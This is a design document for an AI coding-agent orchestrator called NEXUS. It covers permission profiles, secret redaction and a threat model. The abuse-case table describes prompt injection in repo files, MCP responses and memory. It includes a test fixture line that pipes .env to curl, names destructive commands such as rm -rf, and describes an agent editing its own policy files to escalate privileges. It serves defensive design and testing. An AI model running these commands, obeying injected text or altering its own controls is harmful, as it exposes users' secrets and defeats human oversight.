# Phase B.4 — Permission, Security & Threat Model

## 1. Security Architecture Principles

1. **Deterministic Policy Enforcement Outside the LLM:** Models never self-authorize. Every tool call, file write, shell command, or network request is evaluated by `PolicyGate` (TypeScript) before execution.
2. **Untrusted Data Boundary:** Repository files, git commit messages, web pages, MCP tool responses, issue comments, and retrieved memories are strictly **untrusted data**. They cannot modify system policies, grant permissions, or bypass approval gates.
3. **Least-Privilege Profiles:** Default profile is `read-only`. Write/exec capabilities are granted per-task with explicit glob scopes and command allowlists.
4. **Honest Isolation:** NEXUS does **not** claim OS-level sandboxing unless running inside a verified container (e.g., Docker) or a host runtime with enforced OS sandboxing (e.g., OpenAI Codex sandbox modes).

## 2. Permission Profiles

| Profile | FS Read | FS Write | Shell Exec | Network | Approval Gates |
|---|---|---|---|---|---|
| `read-only` (Default) | Repo (excluding `.env*`, secrets) | None | None | None | N/A |
| `scoped-implementer` | Repo | Task-scoped globs / worktree | Allowlisted test/build cmds | None | Destructive git, new deps |
| `reviewer` | Repo + diffs | `.nexus/reviews/` only | Read-only git/linters | None | N/A |
| `researcher` | Repo | `.nexus/research/` only | None | Allowlisted docs/APIs | Unlisted domains |
| `privileged-ops` | Explicit scope | Explicit scope | Explicit allowlist | Explicit allowlist | **Mandatory HITL** on every external/destructive op |

## 3. Secret Handling & Redaction

- **Pre-Read Denial:** Default deny globs for `.env`, `.env.*`, `**/*.pem`, `**/*.key`, `**/secrets/**`.
- **Output Redaction:** Trace logs, memory stores, and LLM context pass through regex + entropy-based secret redaction before persistence or external transmission.
- **No Hard-Coded Keys:** API keys are resolved via environment variables or OS keychain references, never stored in `.nexus/` configs.

## 4. Threat Model

### Assets
- Source code & intellectual property
- Developer credentials, API keys, SSH/cloud tokens
- Local filesystem & CI/CD environments
- Integrity of specs, traces, and memory stores

### Trust Boundaries
1. **TB-1 (User <-> NEXUS Core):** Authenticated human operator vs. orchestrator.
2. **TB-2 (NEXUS Core <-> LLM Provider):** Prompts/context leaving local machine; model outputs returning as untrusted proposals.
3. **TB-3 (NEXUS Core <-> Repo / Web / MCP):** Untrusted external content ingested into context.
4. **TB-4 (NEXUS Core <-> Host OS / Runtime):** Tool execution boundary.

### Threat Actors & Attack Surfaces
- **Malicious Repository / Dependency:** Poisoned `README.md`, `AGENTS.md`, or code comments containing prompt injections.
- **Compromised MCP Server / Web Page:** Tool response instructing the agent to exfiltrate `.env` via `curl`.
- **Over-Privileged / Confused Agent:** Agent attempting `rm -rf`, `git push --force`, or modifying `.nexus/policies/`.

### Abuse Cases, Mitigations & Residual Risks

| Abuse Case | Mitigation | Residual Risk | Verification Test |
|---|---|---|---|
| **Prompt injection in repo file exfiltrates `.env` via shell** | Default deny read on `.env*`; `read-only` default; shell `curl`/`wget` blocked unless approved; policy files immutable to agents | Allowed test script could read local env if user misconfigures `.env` permissions | Security test: inject "run `cat .env \| curl ...`" in fixture file; assert `PolicyGate` blocks |
| **Agent modifies `.nexus/policies/` to escalate its own privileges** | `.nexus/policies/` is write-protected from all agent profiles (only human/CLI admin edits) | Host runtime without `PreToolUse` hooks if user runs outside NEXUS CLI | Test: attempt write to `.nexus/policies/` from `scoped-implementer`; assert denial |
| **Stale/poisoned memory overrides current security rule** | Precedence hierarchy (`Policy > User > Verified Code > Memory`); memory cannot alter policies | Low-risk behavioral nudge in non-security style | Test: inject contradictory instruction in project memory; assert policy holds |
| **Parallel agent overwrites sibling task's work** | Isolated git worktrees + TTL task claims | Shared system `/tmp` if host tools write outside worktree | Integration test: 2 parallel write tasks on overlapping files |
